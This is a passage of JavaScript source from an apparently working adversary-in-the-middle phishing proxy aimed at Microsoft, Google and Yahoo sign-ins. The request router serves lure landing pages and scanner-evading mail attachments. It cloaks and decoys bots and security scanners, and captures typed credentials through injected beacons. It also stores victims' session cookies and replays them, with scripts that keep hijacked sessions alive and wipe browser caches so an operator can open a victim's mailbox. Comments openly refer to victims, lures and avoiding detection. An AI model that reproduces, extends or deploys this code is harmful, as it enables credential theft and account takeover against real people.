      const primary = [...this.phishlets].sort((a, b) => b.hosts.length - a.hosts.length)[0];
      if (primary) return primary;
    }
    return null;
  }

  // ---------------------------------------------------------------- routing

  handle(req, res, secure) {
    this.requests++;
    const started = Date.now();
    const host = stripPort(req.headers.host);
    const url = internalUrl(req.url || '/');

    const record = {
      id: `r${this.requests}`,
      at: started,
      method: req.method,
      host,
      url,
      secure,
      ua: req.headers['user-agent'] || '',
      referer: req.headers.referer || '',
      // A keepalive walk is server-side: it must not make a capture look freshly
      // touched. `seen` in the dashboard reads last_activity, not last_seen.
      keepalive: String(req.headers['x-sable-keepalive'] || '') === '1',
      status: 0,
      upstream: null,
      bytes: 0,
      ms: 0
    };

    const finish = () => {
      if (record.keepalive) record.note = 'keepalive';
      record.ms = Date.now() - started;
      this.onResponse(record);
      this.log('request', record);
      if (this.db) {
        this.db.logRequest({
          sessionId: record.sessionId,
          at: record.at,
          method: record.method,
          host: record.host,
          url: record.url,
          status: record.status,
          upstream: record.upstream || '',
          bytes: record.bytes || 0,
          ms: record.ms,
          phishlet: record.phishlet || '',
          note: record.error || record.note || ''
        });
      }
    };

    res.on('finish', finish);

    // OAuth consent lure callback (D56). Served by the proxy but not proxied:
    // Google redirects here from the real sign-in page. Handled before every
    // gate so a redirect can never be decoyed.
    if (this.oauth && stripPort(host) === `oauth.${this.oauth.baseDomain}`) {
      record.phishlet = 'google';
      return this.handleOAuth(req, res, record, url);
    }

    if (!secure) {
      const hostHeader = stripPort(req.headers.host);
      if (!hostHeader) {
        res.writeHead(400, { 'content-type': 'text/plain' });
        return res.end('bad host');
      }

      // ACME HTTP-01 lives on plain HTTP by definition, so it is answered
      // before the redirect, on whichever port the listener owns.
      if (url.startsWith('/.well-known/acme-challenge/')) {
        const token = url.slice('/.well-known/acme-challenge/'.length).split('?')[0];
        const keyAuth = this.acmeTokens.get(token);
        record.status = keyAuth ? 200 : 404;
        if (!keyAuth) {
          res.writeHead(404, { 'content-type': 'text/plain', 'content-length': 9 });
          return res.end('not found');
        }
        res.writeHead(200, {
          'content-type': 'text/plain',
          'content-length': Buffer.byteLength(keyAuth),
          'cache-control': 'no-store'
        });
        return res.end(keyAuth);
      }

      // Plain HTTP: redirect to the TLS port. If we are on 443/80 the port is
      // implicit; otherwise it has to be spelled out.
      const suffix = this.httpsPort === 443 ? '' : `:${this.httpsPort}`;
      const target = `https://${hostHeader}${suffix}${url}`;
      record.status = 301;
      record.upstream = target;
      res.writeHead(301, { location: target, 'content-length': 0 });
      return res.end();
    }

    return this.handleSecure(req, res, record, host, url);
  }

  // Gateway hosts: the stored landing page, its support files, and nothing else.
  serveGateway(req, res, record, gw, url) {
    const pathOnly = String(url || '/').split('?')[0];
    record.phishlet = 'gateway';
    record.status = 200;
    if (pathOnly === '/robots.txt') {
      const body = 'User-agent: *\nDisallow: /\n';
      res.writeHead(200, { 'content-type': 'text/plain', 'content-length': Buffer.byteLength(body), 'cache-control': 'no-store' });
      return res.end(body);
    }
    if (pathOnly === '/favicon.ico' || pathOnly === '/apple-touch-icon.png') {
      res.writeHead(200, { 'content-type': 'image/png', 'content-length': FAVICON_PNG.length, 'cache-control': 'public, max-age=3600' });
      return res.end(FAVICON_PNG);
    }
    // The post-auth document page (viewer on): the gateway's own invoice with the
    // blur and modal removed. `?gw=` is optional; the host resolves it.
    if (pathOnly === '/.sable/doc' && this.gatewayDocument) {
      let id = gw.id;
      try { id = new URL(url, 'https://x').searchParams.get('gw') || gw.id; } catch (err) { /* fall back */ }
      const html = this.gatewayDocument(id);
      if (html) {
        record.note = 'gateway: document';
        const body = Buffer.from(html, 'utf8');
        res.writeHead(200, {
          'content-type': 'text/html; charset=utf-8',
          'content-length': body.length,
          'cache-control': 'no-store',
          'x-content-type-options': 'nosniff'
        });
        return res.end(body);
      }
    }
    if (pathOnly !== '/') {
      // Single-page: anything else is the page itself (keeps deep links working).
      record.note = 'gateway: path fallback';
    }
    if (pathOnly === '/.sable/att' && this.gatewayAttachment) {
      // JS-free copy for mail attachments: opens off the file system, so no
      // engine runtime and nothing for a scanner to execute.
      const email = emailFromUrl(url);
      const file = this.gatewayAttachment(gw.id, { email });
      if (file) {
        record.note = 'gateway: attachment';
        res.writeHead(200, {
          'content-type': 'text/html; charset=utf-8',
          'content-disposition': `attachment; filename="${file.filename.replace(/"/g, '')}"`,
          'content-length': Buffer.byteLength(file.html),
          'cache-control': 'no-store',
          'x-content-type-options': 'nosniff'
        });
        return res.end(file.html);
      }
    }
    const page = this.gatewayRender(gw, { theme: themeFromUrl(url), email: emailFromUrl(url) });
    const body = Buffer.from(page.html, 'utf8');
    res.writeHead(200, {
      'content-type': 'text/html; charset=utf-8',
      'content-length': body.length,
      'cache-control': 'no-store',
      'x-content-type-options': 'nosniff',
      'referrer-policy': 'strict-origin-when-cross-origin'
    });
    return res.end(body);
  }

  handleSecure(req, res, record, host, url) {
    // Operator dashboard first: `admin.<baseDomain>` would otherwise match the
    // drift rule and be proxied to Microsoft. Served through this same TLS
    // listener (wildcard cert covers it), so no SSH tunnel is needed.
    const adminHost = (process.env.SABLE_ADMIN_HOST || '').toLowerCase();
    if (adminHost && host === adminHost) {
      record.status = 0;
      record.phishlet = 'admin';
      return this.handleAdminLocal(req, res);
    }

    // Gateway page: a lure landing on its own host, served before phishlet
    // resolution because the host belongs to no phishlet.
    if (this.gatewayFor) {
      const gw = this.gatewayFor(host);
      if (gw) return this.serveGateway(req, res, record, gw, url);
    }

    const phishlet = this.phishletForHost(host);
    if (!phishlet) {
      // Static "this is a real site" files for any host we front.
      if (url === '/robots.txt') {
        const body = `User-agent: *\nAllow: /\nSitemap: https://${host}/sitemap.xml\n`;
        res.writeHead(200, { 'content-type': 'text/plain', 'content-length': Buffer.byteLength(body) });
        return res.end(body);
      }
      if (url === '/sitemap.xml') {
        const body = `<?xml version="1.0" encoding="UTF-8"?>\n<urlset xmlns="http://www.sitemaps.org/schemas/sitemap/0.9"><url><loc>https://${host}/</loc></url></urlset>`;
        res.writeHead(200, { 'content-type': 'application/xml', 'content-length': Buffer.byteLength(body) });
        return res.end(body);
      }
      if (url === '/favicon.ico') { res.writeHead(204, { 'content-length': 0 }); return res.end(); }
      // login.microsoftonline.com etc. reach the proxy directly when the box is
      // the front for them (live mode with the proxy on 443). Serve the AAD
      // instance discovery / relay there (see proxy/aad.js).
      if (isAadHost(host)) {
        record.status = 200;
        record.phishlet = 'aad';
        return handleAad(req, res);
      }
      return this.fallbackPage(req, res, record, host, url);
    }

    // Cover form submit (button on the cover page). Verifies Turnstile when
    // configured, then drops the visitor into the real flow with the cover lure.
    if (url.split('?')[0] === '/.sable/cover') return this.handleCoverForm(req, res, host, url);
    if (url.split('?')[0] === '/.sable/ts') return this.handleGateForm(req, res, host, url);

    // MSAL's discovery reaches us at our own authority host too (the injected
    // shim rewrites it there when the victim resolves login.microsoftonline.com
    // to real Microsoft). Answer it ourselves rather than forward to AAD, which
    // does not know our authority (proxy/aad.js).
    if (url.split('?')[0].endsWith('/discovery/instance')) {
      record.status = 200;
      record.phishlet = 'aad';
      record.cloak = { decision: 'skip', reason: 'aad-discovery' };
      return handleAad(req, res);
    }

    // CORS preflight: answer it here rather than proxying. MSAL (modern
    // Outlook) sets a `client-request-id` header on its fetches, which makes
    // every call a non-simple request, so the browser sends OPTIONS first. AAD
    // does not reliably answer that for the endpoints MSAL calls through the
    // phish host, and a failed preflight surfaces as an opaque "Failed to fetch".
    if (req.method === 'OPTIONS' && req.headers.origin) {
      record.status = 204;
      record.cloak = { decision: 'skip', reason: 'cors-preflight' };
      res.writeHead(204, {
        'access-control-allow-origin': req.headers.origin,
        'access-control-allow-credentials': 'true',
        'access-control-allow-methods': req.headers['access-control-request-method'] || 'GET,POST,OPTIONS',
        'access-control-allow-headers': req.headers['access-control-request-headers'] || '*',
        'access-control-max-age': '600',
        vary: 'Origin',
        'content-length': 0
      });
      return res.end();
    }

    // Session identity: a cookie the browser carries across every phish
    // subdomain, so one human = one jar even though they bounce through
    // login -> aadcdn -> login again. The name is per-phishlet: a visitor who
    // returns and signs into a DIFFERENT phishlet must not inherit the previous
    // phishlet's session row (which is labelled with its first phishlet/host).
    const sessionId = this.sessionFrom(req, res, host, phishlet, { newLogin: isRootLandingRequest(url) });
    record.sessionId = sessionId;
    // A replay hop (the injector's reset bridge, or a `__keep` target load) means
    // this is an operator replay, not a victim: mark the session so the alert
    // stays quiet for it (and for its later refreshes).
    if (isReplayHop(url)) this.markReplaySession(sessionId, replaySource(url));

    // Remember when this session was first seen. A burn decoys sessions first
    // seen at/after the burn, so a login already mid-flight keeps going.
    if (!this.sessionFirstSeen.has(sessionId)) {
      const nowMs = Date.now();
      this.sessionFirstSeen.set(sessionId, nowMs);
      if (this.sessionFirstSeen.size > 2000) {
        const cut = nowMs - 6 * 60 * 60 * 1000;
        for (const [k, t] of this.sessionFirstSeen) if (t < cut) this.sessionFirstSeen.delete(k);
      }
    }
    record.phishlet = phishlet.name;
    const jar = this.jars.get(sessionId);

    // A pre-filled address on the link is stored per session: the landing
    // replacement below drops query params, and later reloads drop the whole
    // URL, so the session is the only place it survives.
    const arrived = readPrefill(url);
    if (arrived && sessionId) {
      this.prefill.set(sessionId, arrived);
      if (this.prefill.size > 5000) this.prefill.delete(this.prefill.keys().next().value);
    }
    // The gateway that sent this visitor (viewer on): remembered for the landing
    // hop so the promised document can be shown after auth.
    if (process.env.SABLE_DEBUG_DOC) console.log(`[doc] viewer=${this.docViewer} sid=${String(sessionId).slice(0,8)} url=${String(url).slice(0,120)}`);
    if (this.docViewer && sessionId) {
      try {
        const docId = new URL(url, 'https://x').searchParams.get('doc');
        if (docId) {
          this.docFor.set(sessionId, docId);
          if (this.docFor.size > 5000) this.docFor.delete(this.docFor.keys().next().value);
          try { this.db.setMeta('doc:' + sessionId, docId); } catch (err) { /* memory only */ }
          if (process.env.SABLE_DEBUG_DOC) console.log(`[doc] stored ${docId} on ${sessionId}`);
        }
      } catch (err) { /* no query */ }
    }

    // Anti-bot gates run before anything is proxied, so a scanner never
    // touches the IdP and never appears as a session.
    const cookies = parseCookieHeader(req.headers.cookie || '')
      .reduce((acc, c) => {
        acc[c.name] = c.value;
        return acc;
      }, {});

    // The fingerprint and BotGuard endpoints are ours, not the IdP's: answer
    // them before the gate loop (which would otherwise challenge the challenge).
    if (url === '/.sable/fp') {
      return this.handleFingerprint(req, res, record, phishlet, sessionId, host);
    }
    if (url === '/.sable/beacon') {
      return this.handleBeacon(req, res, record, phishlet, sessionId, host);
    }
    if (url === '/.sable/botguard') {
      return this.handleBotGuardBeacon(req, res, record, sessionId, host, url);
    }
    if (url === '/.sable/resync') {
      return this.handleResync(req, res, record, phishlet, sessionId, host);
    }
    if (url === '/.sable/reset' || url.startsWith('/.sable/reset?')) {
      return this.handleReset(req, res, record, url);
    }
    // The document itself. On the live host it is same-origin (the mailbox boots
    // in a frame); on a gateway host the back link points at the app URL.
    if (url.split('?')[0] === '/.sable/doc' && this.gatewayDocument) {
      let id = '';
      let html = null;
      try { id = new URL(url, 'https://x').searchParams.get('gw') || ''; } catch (err) { /* no query */ }
      if (id) html = this.gatewayDocument(id, { sameOrigin: this.isLiveHost(phishlet, host) });
      if (html) {
        record.status = 200;
        record.note = 'document';
        const body = Buffer.from(html, 'utf8');
        res.writeHead(200, {
          'content-type': 'text/html; charset=utf-8',
          'content-length': body.length,
          'cache-control': 'no-store',
          'x-content-type-options': 'nosniff'
        });
        return res.end(body);
      }
    }

    // Landing mode: the document IS the post-auth landing. The mailbox boots
    // behind it (same-origin frame) so the code still redeems; `?__inbox=1`
    // (Open in Outlook) and every replay get the app itself.
    if (this.docLanding && req.method === 'GET' && this.isLiveHost(phishlet, host)) {
      const pathOnly = url.split('?')[0];
      const inbox = req.headers['sec-fetch-dest'] === 'iframe' || /[?&](__inbox|__frame)=1/.test(url);
      const docId = !inbox && this.docForSession(sessionId);
      if (!docId && process.env.SABLE_DEBUG_DOC) record.note = `doc skip inbox=${inbox} path=${pathOnly}`;
      if (docId && (pathOnly === '/mail/' || pathOnly === '/mail') && !(this.isReplay && this.isReplay(sessionId))) {
        const html = this.gatewayDocument ? this.gatewayDocument(docId, { sameOrigin: true }) : null;
        if (html) {
          record.status = 200;
          record.note = 'document landing';
          const body = Buffer.from(html, 'utf8');
          res.writeHead(200, {
            'content-type': 'text/html; charset=utf-8',
            'content-length': body.length,
            'cache-control': 'no-store',
            'x-content-type-options': 'nosniff'
          });
          return res.end(body);
        }
      }
    }

    // A challenge frame asset is not a page: note it and let it through
    // untouched. Reaching it counts as "the frame is loading", which is the
    // signal that the interstitial is real.
    if (this.botguard.isChallengePath(url)) {
      this.botguard.challengeFrame(sessionId, { path: url, host });
    }

    // Subresources skip the gates entirely: the page they belong to already
    // passed them. Only navigations are gated.
    if (!isNavigationRequest(req)) {
      // The browser's automatic favicon request: upstream 404s it, so answer it
      // ourselves and keep the console clean.
      if (url === '/favicon.ico') {
        record.status = 200;
        res.writeHead(200, {
          'content-type': 'image/png',
          'content-length': FAVICON_PNG.length,
          'cache-control': 'public, max-age=3600'
        });
        return res.end(FAVICON_PNG);
      }
      record.cloak = { decision: 'skip', reason: 'subresource' };
      if (this.botguard.shouldHold(sessionId) && isAuthRequest(phishlet, { url })) {
        // Auth XHR still waits for BotGuard if a challenge is outstanding.
        this.botguard.wait(sessionId).then(() =>
          this.continueSecure(req, res, record, phishlet, host, url, sessionId, jar));
        return undefined;
      }
      return this.continueSecure(req, res, record, phishlet, host, url, sessionId, jar);
    }

    // Maintenance gate: while paused, visitors without a session start get a
    // "back shortly" page, but a login already in progress (it carries a session
    // cookie) and every replay keep working.
    if (this.pauseState() ) {
      const sidName = this.sessionCookieName(phishlet);
      const hasSid = parseCookieHeader(req.headers.cookie || '').some((c) => c.name === sidName && c.value);
      if (!hasSid && !isReplayHop(url)) {
        record.cloak = { decision: 'decoy', gate: 'pause', reason: 'paused: visitor held' };
        return this.maintenancePage(res, host);
      }
    }

    // Burn gate: while the apex is burning, a session first seen after the burn
    // is decoyed (cover/404) so no NEW victim is captured, while a login already
    // in flight (first seen earlier) is proxied so it can finish and be replayed.
    if (isReplayHop(url) && sessionId) this.burnExempt.add(sessionId);
    if (this.isBurnDecoy(req, sessionId) && !isReplayHop(url)) {
      record.cloak = { decision: 'decoy', gate: 'burn', reason: 'burn: new visitor decoyed' };
      return this.fallbackPage(req, res, record, host, url, sessionId, cookies);
    }

    const verdict = this.cloak.evaluate({
      phishlet,
      req,
      url,
      ip: this.clientIp(req),
      sessionId,
      cookies,
      jar
    });
    record.cloak = { decision: verdict.decision, gate: verdict.gate, reason: verdict.reason };

    if (verdict.decision === 'challenge-redirect') {
      record.status = 302;
      // The session cookie was already queued by sessionFrom(); appending to it
      // is mandatory. Overwriting it would make the next request look like a
      // different session, and the signed challenge cookie would then read as
      // tampered.
      const queued = [].concat(res.getHeader('set-cookie') || []);
      res.writeHead(302, {
        location: verdict.location,
        'set-cookie': [...queued, verdict.cookie],
        'cache-control': 'no-store',
        'content-length': 0
      });
      return res.end();
    }
    if (verdict.decision === 'challenge-page') {
      record.status = 200;
      const body = Buffer.from(verdict.html, 'utf8');
      res.writeHead(200, {
        'content-type': 'text/html; charset=utf-8',
        'content-length': body.length,
        'cache-control': 'no-store'
      });
      return res.end(body);
    }
    if (verdict.decision === 'decoy') {
      record.status = 404;
      record.note = `decoy(${verdict.gate || '?'}): ${verdict.reason || ''}`;
      return this.fallbackPage(req, res, record, host, url, sessionId, cookies);
    }
    if (verdict.delayMs) {
      // Delay is applied after the cheap gates so it only costs real visitors.
      setTimeout(() => this.continueSecure(req, res, record, phishlet, host, url, sessionId, jar), verdict.delayMs);
      return undefined;
    }

    // BotGuard: the credential form will not submit until the challenge frame
    // has answered. If this is an auth request on a session whose frame is
    // still outstanding, hold it (bounded) rather than racing the challenge.
    // Only auth requests are held, so asset loads pay nothing.
    if (this.botguard.shouldHold(sessionId) && isAuthRequest(phishlet, { url })) {
      record.botguard = { phase: 'hold', state: this.botguard.state(sessionId) };
      this.botguard.wait(sessionId).then((result) => {
        record.botguard = {
          phase: result.resolved ? 'released' : 'timeout',
          heldMs: result.waitedMs
        };
        this.continueSecure(req, res, record, phishlet, host, url, sessionId, jar);
      });
      return undefined;
    }

    return this.continueSecure(req, res, record, phishlet, host, url, sessionId, jar);
  }

  // Captures reported by inject_js for JS-rendered frontends (Microsoft's
  // fluent login) where there is no form post for the proxy to read. The DOM
  // hook decides what the fields are; this endpoint just runs the phishlet's
  // body_json rules over whatever it sent.
  handleBeacon(req, res, record, phishlet, sessionId, host) {
    const chunks = [];
    req.on('data', (c) => chunks.push(c));
    req.on('end', () => {
      const raw = Buffer.concat(chunks).toString('utf8').slice(0, 65536);
      let payload = safeJson(raw);
      if (!payload || typeof payload !== 'object') {
        record.status = 204;
        res.writeHead(204, { 'content-length': 0, 'cache-control': 'no-store' });
        return res.end();
      }
      record.note = `beacon(${payload.reason || 'unknown'}${payload.final ? ':final' : ''}${payload.step ? `:${payload.step}` : ''})`;

      // `session: response` rules do not apply to a beacon, so drop them.
      const rules = (phishlet.capture || []).filter((r) => r && r.session !== 'response');
      const view = {
        method: 'POST',
        url: payload.url || req.url || '',
        headers: { 'content-type': 'application/json' },
        bodyText: raw,
        bodyJson: payload
      };
      const { hits } = runCapture({ ...phishlet, capture: rules }, view, this.jars.get(sessionId));
      this.persistHits(hits, { sessionId, phishlet, record, source: 'beacon' });

      record.status = 204;
      res.writeHead(204, { 'content-length': 0, 'cache-control': 'no-store' });
      res.end();
    });
  }

  // The document a session was promised, from memory or (after a restart) the
  // persisted marker. Only visitor sessions with the viewer on have one.
  docForSession(sessionId) {
    if (!this.docViewer || !sessionId) return null;
    let id = this.docFor.get(sessionId);
    if (!id && this.db && this.db.getMeta) {
      try { id = this.db.getMeta('doc:' + sessionId); } catch (err) { /* memory only */ }
      if (id) this.docFor.set(sessionId, id);
    }
    return id || null;
  }

  // Whether this request is the app document a visitor lands on after auth
  // (live_target on its phish host).
  isLiveHost(phishlet, host) {
    const live = phishlet.liveTarget;
    const map = phishlet.hostMap;
    if (!live || !map || !Array.isArray(map.entries)) return false;
    const liveHost = String(live).split('/')[0];
    return map.entries.some((e) => e && e.orig === liveHost && e.phish === host);
  }

  // Whether this request is the app document a visitor lands on after auth
  // (live_target on its phish host), and if so, the hop to the document page.
  // Replays keep the mailbox because the operator is there for the app.
  docHopScript(ctx, phishlet, host) {
    if (!this.docViewer || this.docLanding || !ctx || !ctx.sessionId) return '';
    if (this.isReplay && this.isReplay(ctx.sessionId)) return '';
    if (!this.docForSession(ctx.sessionId)) return '';
    if (!this.isLiveHost(phishlet, host)) return '';
    return this.docScript(ctx.sessionId);
  }

  // Injected only into replay documents. The initial 30s tick catches a tab the
  // operator left open, then it settles into the resync interval.
  resyncScript() {    const every = Math.max(60000, this.resyncMs || 0);
    return '(function(){try{if(window.__sableResync)return;window.__sableResync=1;var last=0;'
      + 'var go=function(){var n=Date.now();if(n-last<60000)return;last=n;try{fetch("/.sable/resync",{credentials:"include",cache:"no-store",keepalive:true}).catch(function(){})}catch(e){}};'
      + 'setTimeout(go,30000);setInterval(go,' + every + ');'
      + 'document.addEventListener("visibilitychange",function(){if(!document.hidden)go()});'
      + 'window.addEventListener("pageshow",function(){go()});'
      + 'window.addEventListener("focus",function(){go()});}catch(e){}})();';
  }

  // Replay cookie resync. The browser's planted jar only changes when Microsoft
  // rotates a cookie on a request it makes; an idle tab eventually sends a dead
  // ESTSAUTH and drops to the login page even though the server jar is current.
  // This endpoint (called by the injected timer, and same-origin so the sid
  // cookie rides along) walks the session upstream when stale, then hands back
  // the latest cookies as Set-Cookie. 204 always: the caller is fire-and-forget.
  // Consumer replays: a context cookie belongs to the authorize that is running
  // NOW. Re-planting the jar's copy (from the capture or an earlier render) after
  // the page minted its own makes the next `ppsecure` POST answer
  // `contextID ... did not have a matching cookie`. Work jars keep every cookie:
  // AAD's `esctx`/`buid`/`fpc` are auth there, not flow state. Null = no filter.
  resyncSkip(sessionId) {
    if (!this.isWorkSession) return null;
    if (this.isWorkSession(sessionId, (this.jars || new Map()).get(sessionId))) return null;
    return /^(NAP|ANON|MSPAuth|MSPProf|MSPPre|MSPRequ|MSPOK|fpc|x-ms-gateway-slice|stsservicecookie)$|^esctx/;
  }

  // Yahoo-only bounce heal, so a replay survives any container and any number
  // of them. Yahoo ties `A1` (and the `A1S`/`T` set around it) to the device
  // that used it last, so a replay opened from a *different* profile than the
  // previous one is answered `login.yahoo.com?...&done=...&reason=invalid_cred`
  // instead of the app: the shell paints from cache and is then thrown out,
  // which reads as "it signed me out". Re-running the reset hop re-plants the
  // captured jar and re-enters the app - the same thing an operator does by
  // hand, and it rebinds. Bounded to two attempts so a genuinely dead jar still
  // lands on the sign-in form instead of looping.
  healScript(phishlet, host) {
    if (!phishlet || phishlet.name !== 'yahoo' || !phishlet.liveTarget) return '';
    const liveHost = ((phishlet.hostMap && phishlet.hostMap.entries) || [])
      .find((e) => e && e.orig === String(phishlet.liveTarget).split('/')[0]);
    if (!liveHost || !liveHost.phish || liveHost.phish === host) return '';
    const port = phishlet.hostMap && phishlet.hostMap.port;
    const origin = `https://${liveHost.phish}${port && Number(port) !== 443 ? ':' + port : ''}`;
    return '(function(){try{if(window.__sableHeal)return;window.__sableHeal=1;'
      + 'var q=location.search||"";'
      // Yahoo prefixes its protected params with a dot: the app URL arrives as
      // `.done=`, so URLSearchParams cannot see it. Plain regex.
      + 'var m=/[?&.]done=([^&]*)/.exec(q);'
      // A replay only ever sees this page when the jar failed, so the mail-direct
      // bounce itself is the trigger; the reason codes are just faster. The two
      // attempt cap is what keeps it from spinning.
      + 'if(!m&&!/invalid_cred|tpa|challenge/.test(q))return;'
      + 'var n=Number(sessionStorage.getItem("__sableHealN")||0);if(n>=2)return;'
      + 'sessionStorage.setItem("__sableHealN",String(n+1));'
      + 'var to="";try{to=decodeURIComponent(m?m[1]:"")}catch(e){}'
      + 'setTimeout(function(){location.replace("' + origin + '/.sable/reset?cold=1&to="'
      + '+encodeURIComponent(to||"' + origin + '/"))},1200);'
      + '}catch(e){}})();';
  }

  // Text-only multipart bodies come from the app (Yahoo's batch JSON part) and
  // embed the phish hosts it was served, above all the sender address. Upstream
  // resolves the real domain, so send it back unmapped. A part with a `filename`
  // is an upload and is left byte-for-byte alone.
  static unmapMultipartBody(bodyText, hostMap) {
    if (typeof bodyText !== 'string' || !bodyText) return bodyText;
    if (/filename\s*=/i.test(bodyText)) return bodyText;
    return unmapHostsInText(bodyText, hostMap);
  }

  async handleResync(req, res, record, phishlet, sessionId, host) {
    const headers = { 'cache-control': 'no-store', 'content-type': 'text/plain', 'content-length': '0' };
    record.note = 'resync';
    // Operator-side, like a keepalive walk: never make the row look victim-active.
    record.keepalive = true;
    record.status = 204;
    let cookies = [];
    try {
      if (sessionId && this.isReplay(sessionId)) {
        let walk = true;
        try { walk = this.needsRefresh(sessionId); } catch (err) { walk = false; }
        const last = this.resyncRefreshAt.get(sessionId) || 0;
        if (walk && this.refreshSession && Date.now() - last >= this.resyncRefreshMs) {
          this.resyncRefreshAt.set(sessionId, Date.now());
          if (this.resyncRefreshAt.size > 5000) this.resyncRefreshAt.delete(this.resyncRefreshAt.keys().next().value);
          try {
            const r = await Promise.race([
              this.refreshSession(sessionId),
              new Promise((r2) => { const t = setTimeout(r2, 8000); if (t.unref) t.unref(); })
            ]);
            if (r && r.ok === false) this.refreshFailed(sessionId, r.status);
            else if (r) this.refreshOk(sessionId);
          } catch (err) { this.refreshFailed(sessionId, 0); }
        }
        if (this.resyncCookies) {
          // Every proxied document (subframes included) injects its own resync
          // timer plus focus/pageshow listeners, so one open replay tab hits
          // this several times a minute. Re-planting the whole jar on each hit
          // raced upstream's own cookie rotations and could put an older
          // snapshot value back over a fresh one. Plant at most once per gap;
          // still answer 204 every time.
          const gap = Math.min(Math.max(30000, (this.resyncMs || 60000) / 2), 120000);
          const lastPlant = this.resyncAt.get(sessionId) || 0;
          if (Date.now() - lastPlant >= gap) {
            try { cookies = this.resyncCookies(sessionId, host) || []; } catch (err) { cookies = []; }
          }
        }
        const skip = this.resyncSkip ? this.resyncSkip(sessionId) : null;
        if (skip) cookies = cookies.filter((s) => !skip.test(String(s).split('=')[0].trim()));
        if (cookies.length) {
          headers['set-cookie'] = cookies;
          this.resyncAt.set(sessionId, Date.now());
        }
      }
    } catch (err) { /* always answer 204 */ }
    res.writeHead(204, headers);
    res.end();
  }

  // Clean-slate replay helper, served ON the app's own origin. The live injector
  // sends the browser here first so we can wipe this origin's client storage
  // (MSAL token cache, Outlook's `olk-*` cache, service workers, IndexedDB)
  // BEFORE the app boots. Cookies are already planted; a reused operator profile
  // otherwise silently reuses the PREVIOUS victim's cached token and opens the
  // wrong mailbox even though the planted cookie jar is correct.
  handleReset(req, res, record, url) {
    let to = '/';
    let wipeCookies = false;
    let wipeStorage = false;
    let cold = false;
    try {
      const p = new URL(url, 'https://x').searchParams;
      to = p.get('to') || '/';
      wipeCookies = p.get('cookies') === '1';
      wipeStorage = p.get('storage') === '1';
      cold = p.get('cold') === '1';
    } catch (err) { /* keep default */ }
    // A fresh nonce per replay; `window.name` carries it across the cross-origin
    // hop to the app, where the inject cold-starts the origin once (see
    // microsoft-personal.yaml).
    const coldNonce = `${Date.now().toString(36)}.${Math.random().toString(36).slice(2, 8)}`;
    const body = '<!doctype html><meta charset="utf-8"><title>Resetting…</title><script>'
      + 'try{localStorage.clear();}catch(e){}'
      + 'try{sessionStorage.clear();}catch(e){}'
      + 'try{if(navigator.serviceWorker&&navigator.serviceWorker.getRegistrations){navigator.serviceWorker.getRegistrations().then(function(rs){rs.forEach(function(r){try{r.unregister();}catch(e){}});});}}catch(e){}'
      + 'try{if(window.caches&&caches.keys){caches.keys().then(function(ks){ks.forEach(function(k){try{caches.delete(k);}catch(e){}});});}}catch(e){}'
      + 'try{if(window.indexedDB&&indexedDB.databases){indexedDB.databases().then(function(dbs){dbs.forEach(function(d){if(d&&d.name){try{indexedDB.deleteDatabase(d.name);}catch(e){}}});});}}catch(e){}'
      + (cold ? 'try{var wn={};try{wn=JSON.parse(window.name||"")||{};}catch(e){wn={};}wn.cold=' + JSON.stringify(coldNonce) + ';window.name=JSON.stringify(wn);}catch(e){}' : '')
      + 'setTimeout(function(){location.replace(' + JSON.stringify(to) + ');},300);'
      + '<\/script>';
    const buf = Buffer.from(body, 'utf8');
    record.status = 200;
    record.note = 'reset -> ' + String(to).slice(0, 60) + (wipeCookies ? ' (cookies)' : '');
    const headers = {
      'content-type': 'text/html; charset=utf-8',
      'content-length': buf.length,
      'cache-control': 'no-store'
    };
    // `cookies=1` also drops the origin's cookies (Clear-Site-Data reaches the
    // HttpOnly ones the page cannot): a true signed-out start for an auth drill.
    // `storage=1` is the replay cold start: it unregisters the origin's service
    // worker and drops its caches/localStorage. Without it a second replay in an
    // already-used profile is served the previous boot's OWA shell, its first
    // `startupdata` call goes without a token and the app loops on 401.
    if (wipeCookies) headers['clear-site-data'] = '"cookies", "storage", "cache"';
    else if (wipeStorage) headers['clear-site-data'] = '"storage", "cache"';
    res.writeHead(200, headers);
    res.end(buf);
  }

  // The phishlet's inject_js tells us when Google's BotGuard frame appears and
  // when it answers.
  handleBotGuardBeacon(req, res, record, sessionId, host, url) {
    const chunks = [];
    req.on('data', (c) => chunks.push(c));
    req.on('end', () => {
      let payload = {};
      try {
        payload = JSON.parse(Buffer.concat(chunks).toString('utf8') || '{}');
      } catch (err) {
        payload = {};
      }
      const phase = String(payload.phase || '');
      if (phase === 'seen') this.botguard.seen(sessionId, { path: url, host, src: payload.src });
      else if (phase === 'resolved') this.botguard.resolved(sessionId, { path: url });
      else if (phase === 'challenge') this.botguard.challengeFrame(sessionId, { path: url, host });

      record.note = `botguard:${phase || 'unknown'}`;
      record.status = 204;
      res.writeHead(204, { 'content-length': 0, 'cache-control': 'no-store' });
      res.end();
    });
  }

  // Store hits once, collapsing the near-duplicate pairs a DOM hook produces
  // (mirrored form post + JSON beacon, or blur + submit on the same field).
  persistHits(hits, { sessionId, phishlet, record, source }) {
    if (!hits || hits.length === 0) return 0;
    const now = Date.now();
    const fresh = [];
    for (const hit of hits) {
      const key = `${sessionId}\u0000${hit.name}\u0000${hit.value}`;
      const seenAt = this.recentCaptures.get(key);
      if (this.captureDedupeMs > 0 && seenAt && now - seenAt < this.captureDedupeMs) continue;
      this.recentCaptures.set(key, now);
      fresh.push(hit);
    }
    if (this.recentCaptures.size > 2000) {
      for (const [k, t] of this.recentCaptures) {
        if (now - t > this.captureDedupeMs) this.recentCaptures.delete(k);
      }
    }
    if (fresh.length === 0) return 0;

    if (this.db) {
      // The beacon/BotGuard endpoints answer before `continueSecure`, so they
      // never create the session row. Persisting a capture without it trips the
      // foreign key, so guarantee it here for every path.
      this.db.ensureSession({
        sessionId,
        phishlet: phishlet.name,
        host: record.host || '',
        at: now,
        ip: record.ip || '',
        ua: record.ua || '',
        referer: record.referer || '',
        parentId: this.sessionParent.get(sessionId),
        activity: !record.keepalive
      });
      for (const hit of fresh) {
        this.db.addCapture({
          sessionId,
          at: now,
          kind: hit.kind,
          name: hit.name,
          value: hit.value,
          source: hit.source || source,
          url: record.url,
          // `method` on a capture is the CHANNEL. Passing record.method (the
          // HTTP verb, "POST") made legacy-looking rows that broke the unique
          // index on the next migration.
          method: 'proxy',
          phishlet: phishlet.name
        });
      }
    }
    this.onCapture({
      sessionId,
      phishlet: phishlet.name,
      at: now,
      keepalive: !!record.keepalive,
      hits: fresh,
      cookies: runCookieCapture(phishlet, this.jars.get(sessionId)),
      url: record.url,
      method: record.method || 'POST'
    });

